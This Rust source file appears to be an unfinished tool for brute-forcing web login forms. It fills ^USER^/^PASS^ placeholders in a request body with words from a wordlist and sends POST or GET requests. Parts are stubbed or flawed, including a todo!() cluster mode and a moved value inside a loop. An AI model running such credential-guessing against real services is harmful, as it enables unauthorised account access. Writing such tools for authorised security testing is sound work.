use std::{fs::File, io::{BufRead, BufReader, Lines}, path::{Path, PathBuf}};
use reqwest::{Client, Method, Response};
use tokio::io;

pub enum BruteType {
    Snipe,
    Cluster
}

pub enum AttackType {
    Form
}

pub async fn send_req(client: Client, url: &String, body: String, method: Method, attack_type: AttackType) -> io::Result<Option<Response>> {
    let res = match method {
        Method::GET => {
            client.get(url)
            .body(body)
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send().await
        }, 
        Method::POST => {
            client.post(url)
            .body(body)
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send().await
        },
        _ => {
            return Err(io::Error::new(std::io::ErrorKind::InvalidInput, "Invalid method given"))
        }
    };

    if let Ok(res) = res {
        return Ok(Some(res))
    }

    Ok(None)
}

pub async fn send_reqs(client: Client, url: String, body: String, method: Method, wordlists: Vec<PathBuf>, brute_type: BruteType, attack_type: AttackType) -> Vec<Response> {
    let mut responses = Vec::new();
    let mut lines = wordlists.iter().filter_map(|wordlist| {
        File::open(wordlist).ok().map(|file| {
            BufReader::new(file).lines().filter_map(|w| w.ok())
        })
    }).collect::<Vec<_>>();

    loop {
        let word = lines[0].next();
        match word {
            Some(word) => {
                let mut body = body.clone();
                match brute_type {
                    BruteType::Snipe => {
                        body = body.replace("^USER^", word.as_str());
                        body = body.replace("^PASS^", word.as_str());
                    },
                    BruteType::Cluster => {
                        todo!()
                    }
                }

                let response = send_req(client.clone(), &url, body.clone(), method.clone(), attack_type).await;

                match response {
                    Ok(Some(response)) => {
                        responses.push(response);
                    },
                    Ok(None) => {},
                    Err(e) => {
                        eprintln!("{e}");
                    }
                }
            },
            None => {
                break;
            }
        }
    }

    responses
}